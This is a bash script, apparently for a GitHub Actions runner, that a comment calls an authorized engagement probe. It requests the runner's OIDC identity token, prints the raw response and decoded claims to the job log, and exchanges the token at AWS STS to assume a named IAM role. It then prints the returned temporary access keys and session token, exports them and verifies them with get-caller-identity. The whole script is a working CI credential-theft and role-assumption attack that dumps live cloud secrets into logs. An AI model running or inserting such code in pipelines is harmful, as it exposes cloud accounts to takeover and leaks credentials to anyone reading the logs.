#!/usr/bin/env bash
# OIDC -> STS AssumeRoleWithWebIdentity probe (authorized engagement true_dex / Inc4 dev account)
set -u
echo "=== OIDC_PROBE_START ==="
echo "OIDC_URL_SET=${ACTIONS_ID_TOKEN_REQUEST_URL:+yes}"
if [ -z "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then echo "OIDC_UNAVAILABLE"; echo "=== OIDC_PROBE_END ==="; exit 0; fi
RESP=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com")
echo "OIDC_RESPONSE_RAW=$RESP"
TOK=$(printf '%s' "$RESP" | python3 -I -c "import sys,json;print(json.load(sys.stdin).get('value',''))" 2>/dev/null || true)
if [ -z "$TOK" ]; then echo "OIDC_TOKEN_EMPTY"; echo "=== OIDC_PROBE_END ==="; exit 0; fi
python3 -I - "$TOK" <<'PY' || true
import sys,base64,json
t=sys.argv[1]
p=t.split('.')[1]; p+='='*(-len(p)%4)
try:
    d=json.loads(base64.urlsafe_b64decode(p))
    keep={k:d.get(k) for k in ('iss','sub','aud','ref','repository','repository_owner','event_name','workflow','job_workflow_ref')}
    print('JWT_CLAIMS='+json.dumps(keep))
except Exception as e:
    print('JWT_DECODE_ERR='+repr(e))
PY
echo "=== STS_ASSUME_START ==="
XML=$(curl -sS "https://sts.amazonaws.com/" \
  --data-urlencode "Action=AssumeRoleWithWebIdentity" \
  --data-urlencode "Version=2011-06-15" \
  --data-urlencode "RoleArn=arn:aws:iam::131475704591:role/my-github-actions-role" \
  --data-urlencode "RoleSessionName=probe-$(date +%s)" \
  --data-urlencode "DurationSeconds=3600" \
  --data-urlencode "WebIdentityToken=$TOK")
printf '%s\n' "$XML"
echo "=== STS_ASSUME_END ==="
AK=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<AccessKeyId>([^<]+)</AccessKeyId>',s);print(m.group(1) if m else '')" 2>/dev/null || true)
if [ -n "$AK" ] && command -v aws >/dev/null 2>&1; then
  export AWS_ACCESS_KEY_ID="$AK"
  export AWS_SECRET_ACCESS_KEY=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<SecretAccessKey>([^<]+)</SecretAccessKey>',s);print(m.group(1) if m else '')" 2>/dev/null)
  export AWS_SESSION_TOKEN=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<SessionToken>([^<]+)</SessionToken>',s);print(m.group(1) if m else '')" 2>/dev/null)
  echo "=== CALLER_IDENTITY ==="
  aws sts get-caller-identity 2>&1 | head -20 || true
fi
echo "=== OIDC_PROBE_END ==="
exit 0
